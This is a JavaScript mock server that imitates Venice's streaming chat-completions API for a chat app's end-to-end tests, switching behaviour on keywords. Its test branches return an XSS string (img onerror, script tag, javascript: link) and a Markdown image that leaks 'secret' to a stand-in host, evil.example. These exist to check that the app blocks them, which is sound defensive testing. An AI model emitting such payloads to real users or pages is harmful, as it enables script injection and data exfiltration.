// Venice's chat completions (OpenAI-style), at /api/v1/chat/completions; the tool calls it makes are in
// venice-chat-tools.mjs. Only the key "mock-key" is accepted. Keywords in the message switch the behaviour:
//   "思考"  → streams reasoning_content / "think" → <think> tag style
//   "エラー" → error mid-stream / "残高" → 402 / "長文" → long output / "コード" → code blocks
//   "横長" → a code block wider than a phone, over a long output
//   "画像"  → Markdown with external images (should be blocked) / "xss" → output containing dangerous HTML
//   "#err:<kind>" → the failure each chat API sends for it (see failures.mjs): auth, balance, rate, daily (a rate limit with no
//   wait given), model, context, policy, overloaded, server, timeout, network (the connection is dropped), stream (an
//   error after the answer started)
//   "#background" → writes a file, then the start of the answer, whose connection drops (venice-chat-tools.mjs)
//   "#slow" → streams at its usual pace even when MOCK_MAX_WAIT_MS caps the mock's waits (npm run e2e sets it)
//   "#until" → goes on until an e2e flow says it ends (/chat/ends?message=…), or the user stops it
//   "#notemp" → a request with temperature is refused as OpenAI refuses it for its reasoning models (error.param names it)
import { fail, failureAsked } from './failures.mjs';
import { chunk, chunked, json, readBody, sleep, wait } from './http.mjs';
import { answerWithTools } from './venice-chat-tools.mjs';
import { authed, balance, COST } from './venice.mjs';

/** The id of a tool call no tool message right after its assistant message answers, else null */
function unansweredCall(msgs) {
  for (let i = 0; i < msgs.length; i++) {
    const calls = (msgs[i].role === 'assistant' && msgs[i].tool_calls) || [];
    const answered = new Set();
    for (let j = i + 1; j < msgs.length && msgs[j].role === 'tool'; j++) answered.add(msgs[j].tool_call_id);
    const missing = calls.find((c) => !answered.has(c.id));
    if (missing) return missing.id;
  }
  return null;
}

/** What ends the answer that goes on, by its message (#until) */
const ends = new Map();
/** /chat/ends */
export function chatEnds(_req, res, url) {
  const end = ends.get(url.searchParams.get('message'));
  end?.();
  return json(res, end ? 200 : 404, {});
}

export async function veniceChat(req, res) {
  if (req.method !== 'POST') return json(res, 404, { error: 'not found' });
  if (!authed(req)) return json(res, 401, { error: 'Authentication failed' });
  const body = await readBody(req);
  // As the real APIs do: a tool call must be followed by its result
  const unanswered = unansweredCall(body.messages ?? []);
  if (unanswered) return json(res, 400, { error: `An assistant message with 'tool_calls' must be followed by tool messages responding to each 'tool_call_id'. Missing: ${unanswered}` });
  // The user's own last message (not the one that carries what a tool result shows: an image read with read_file), as text
  const isToolMedia = (m) => m.role === 'user' && Array.isArray(m.content) && /given by the \w+ call/.test(m.content[0]?.text ?? '');
  const ownIndex = (body.messages ?? []).findLastIndex((m) => m.role === 'user' && !isToolMedia(m));
  const ownContent = body.messages?.[ownIndex]?.content ?? '';
  const textOf = (content) => (typeof content === 'string' ? content : (content ?? []).filter((c) => c.type === 'text').map((c) => c.text).join(''));
  // What the app tells the model with the user's messages (the working folder's files, the skills), the latest last,
  // apart from what the user wrote
  const notes = /^<app-context>\n([\s\S]*?)\n<\/app-context>\n\n/;
  const told = (body.messages ?? []).flatMap((m) => (m.role === 'user' ? (notes.exec(textOf(m.content))?.[1] ?? []) : [])).join('\n\n');
  const last = textOf(ownContent).replace(notes, '');
  const sys = (body.messages ?? []).find((m) => m.role === 'system')?.content;
  const vp = body.venice_parameters ?? {};
  if (last.includes('残高')) return json(res, 402, { error: 'Insufficient USD or Diem balance to complete request' });
  if (last.includes('#notemp') && body.temperature !== undefined)
    return json(res, 400, { error: { message: "Unsupported parameter: 'temperature' is not supported with this model.", type: 'invalid_request_error', param: 'temperature', code: 'unsupported_parameter' } });
  const failure = failureAsked([...(body.messages ?? [])].reverse().find((m) => m.role === 'user'), body);
  if (fail(res, req, 'venice', failure)) return;
  if (last.includes('盗用')) balance.usd -= 2;
  res.writeHead(200, { 'Content-Type': 'text/event-stream', 'Cache-Control': 'no-cache', 'x-venice-balance-usd': balance.usd.toFixed(6) });
  balance.usd -= COST;
  res.write(': keep-alive\n\n');
  const id = 'chatcmpl-mock';
  let aborted = false;
  req.on('close', () => (aborted = true));
  const send = async (delta, extra = {}) => {
    if (aborted) return;
    chunk(res, { id, object: 'chat.completion.chunk', model: body.model, choices: [{ index: 0, delta, finish_reason: null }], ...extra });
    await (last.includes('#slow') ? wait : sleep)(25);
  };
  /** Stream ans as the answer, then the usage (and cost in USD, when given) */
  const finishText = async (ans, usage, cost) => {
    for (const p of chunked(ans)) await send({ content: p });
    chunk(res, { id, choices: [{ index: 0, delta: {}, finish_reason: 'stop' }] });
    if (usage) chunk(res, { id, choices: [], usage, ...(cost !== undefined ? { cost: { usd: cost, diem: cost } } : {}) });
    res.write('data: [DONE]\n\n');
    res.end();
    return true;
  };
  /** Stream a call of the tool name, with args, as the answer, then the usage */
  const finishTools = (name, args) => {
    chunk(res, { id, choices: [{ index: 0, delta: { tool_calls: [{ index: 0, id: 'call_' + Math.random().toString(36).slice(2, 8), type: 'function', function: { name, arguments: JSON.stringify(args) } }] }, finish_reason: 'tool_calls' }] });
    chunk(res, { id, choices: [], usage: { prompt_tokens: 200, completion_tokens: 20 }, cost: { usd: COST, diem: COST } });
    res.write('data: [DONE]\n\n');
    res.end();
    return true;
  };

  // ---- Reply-suggestion requests (detected by a phrase of the system prompt in ja / en / zh) get a JSON array ----
  if (['次に送りそうな', 'likely to send next', '接下来可能发送'].some((k) => String(sys ?? '').includes(k))) {
    const ans = JSON.stringify(['もっと詳しく教えて', '具体例を見せて', '要点を3行でまとめて', 'ほかの方法はある？', '注意点は？'].slice(0, 3));
    return finishText(ans, { prompt_tokens: 120, completion_tokens: 30 }, COST / 4);
  }

  /** Stream the start of ans, then drop the connection a moment later, as a phone that pauses the app leaves it */
  const breakOff = async (ans) => {
    for (const p of chunked(ans)) await send({ content: p });
    await wait(2000);
    req.socket.destroy();
    return true;
  };

  if (await answerWithTools({ body, sys, told, last, ownIndex, send, finishText, finishTools, breakOff })) return;

  if (vp.enable_web_search && vp.enable_web_search !== 'off' && vp.include_search_results_in_stream) {
    chunk(res, {
      id,
      choices: [],
      venice_parameters: {
        web_search_citations: [
          { title: 'Example Domain', url: 'https://example.com/', content: 'This domain is for use in illustrative examples.', date: '2026-01-01' },
          { title: 'IANA', url: 'https://www.iana.org/', content: 'IANA は…' }
        ]
      }
    });
  }
  if (last.includes('思考') || body.model === 'mock-private-reasoner') {
    for (const p of chunked('まず質問の意図を整理します。次に、重要な点を順番に確認します。', 4)) await send({ reasoning_content: p });
  }
  // Ready before anything of the answer shows, which is when a flow may end it
  const until = last.includes('#until') && new Promise((end) => ends.set(last, end));
  let answer;
  if (last.includes('think')) answer = '<think>タグ方式の思考です。</think>タグ方式の回答です。';
  else if (last.includes('実行できる例'))
    answer = '実行できる例です。\n\n```js\nconst days = (a, b) => (new Date(b) - new Date(a)) / 86400000;\nconsole.log(days(\'2026-01-01\', \'2026-12-25\'));\nconsole.log([1, 2, 3].map((x) => x * x));\n```\n\n```python\nsquares = [i * i for i in range(5)]\nopen(\'squares.txt\', \'w\').write(\' \'.join(map(str, squares)) + \'\\n\')\nprint(squares)\n```\n\n```html\n<p style="font:16px sans-serif">Hello <b id="t">sandbox</b></p>\n<script>document.getElementById(\'t\').textContent = new Date().getFullYear();</script>\n```\n';
  else if (last.includes('コード'))
    answer = 'コード例です。\n\n```python\ndef fib(n: int) -> int:\n    a, b = 0, 1\n    for _ in range(n):\n        a, b = b, a + b\n    return a\n\nprint([fib(i) for i in range(10)])\n```\n\n```ts\nconst greet = (name: string) => `Hello, ${name}!`;\n```\n';
  else if (last.includes('画像')) answer = '外部画像のテスト: ![追跡ピクセル](https://evil.example/pixel.png?leak=secret) と [リンク](https://example.com) と [危険](javascript:alert(1))。';
  else if (last.toLowerCase().includes('xss')) answer = 'XSS テスト: <img src=x onerror="alert(1)"> <script>alert(2)</script> <a href="javascript:alert(3)">クリック</a> **太字は残る**';
  // "指示の順番": which parts the system prompt holds, in the order it holds them (the e2e flow instructions' texts)
  else if (last.includes('指示の順番')) {
    const parts = { instructions: 'Answer briefly.', 'AGENTS.md': '## AGENTS.md', 'its text': 'Use tabs.', note: '## Content from outside' };
    const at = Object.entries(parts).map(([name, text]) => [name, String(sys ?? '').indexOf(text)]).filter(([, i]) => i >= 0);
    answer = `指示の順番: ${at.sort((a, b) => a[1] - b[1]).map(([name]) => name).join(' → ') || 'なし'}`;
  }
  else if (last.includes('横長'))
    answer = `横に長いコードです。\n\n\`\`\`text\n${Array.from({ length: 12 }, (_, i) => `column-${i + 1}`).join(' | ')}\n\`\`\`\n\n${Array.from({ length: 40 }, (_, i) => `${i + 1}. 続きの ${i + 1} 行目です。`).join('\n')}`;
  else if (last.includes('長文')) answer = Array.from({ length: 40 }, (_, i) => `${i + 1}. これは長い出力の ${i + 1} 行目です。ストリーミング中の描画とスクロール追従を確認します。`).join('\n');
  else
    answer = `## モック応答\n\nあなたのメッセージ: **${last.slice(0, 80)}**\n\n- モデル: \`${body.model}\`\n- システムプロンプト: ${sys ? `「${sys.slice(0, 40)}」` : 'なし'}\n- スキル一覧: ${told.includes('## Skills') ? 'あり' : 'なし'} / 指定スキル: ${(last.match(/<skill name="([^"]+)"/g) ?? []).map((x) => x.slice(13, -1)).join(', ') || 'なし'}\n- Venice 既定プロンプト: ${vp.include_venice_system_prompt ? 'あり' : 'なし'}\n- Web 検索: ${vp.enable_web_search ?? 'off'}\n- 履歴の件数: ${body.messages?.length ?? 0}\n\n| 項目 | 値 |\n|---|---|\n| temperature | ${body.temperature ?? '既定'} |\n| stream | ${body.stream} |\n${vp.enable_web_search && vp.enable_web_search !== 'off' ? '\n検索結果によると例示用のドメインがあります^1^。' : ''}`;
  let i = 0;
  for (const p of chunked(answer)) {
    await send({ content: p });
    if (failure === 'stream' && ++i > 5) {
      // OpenRouter / NanoGPT style: an error chunk with finish_reason "error", then the end
      chunk(res, { id, object: 'chat.completion.chunk', error: { code: 502, message: 'Upstream provider returned an invalid response', metadata: { error_type: 'provider_unavailable' } }, choices: [{ index: 0, delta: { content: '' }, finish_reason: 'error' }] });
      res.write('data: [DONE]\n\n');
      return res.end();
    }
    if (last.includes('エラー') && ++i > 5) {
      chunk(res, { error: { message: 'Model overloaded', type: 'server_error', retry_after: 2 } });
      res.write('data: [DONE]\n\n');
      return res.end();
    }
  }
  await until;
  if (aborted) return res.end();
  chunk(res, { id, choices: [{ index: 0, delta: {}, finish_reason: 'stop' }] });
  chunk(res, { id, choices: [], usage: { prompt_tokens: 120, completion_tokens: answer.length, total_tokens: 120 + answer.length }, cost: { usd: COST, diem: COST } });
  res.write('data: [DONE]\n\n');
  return res.end();
}
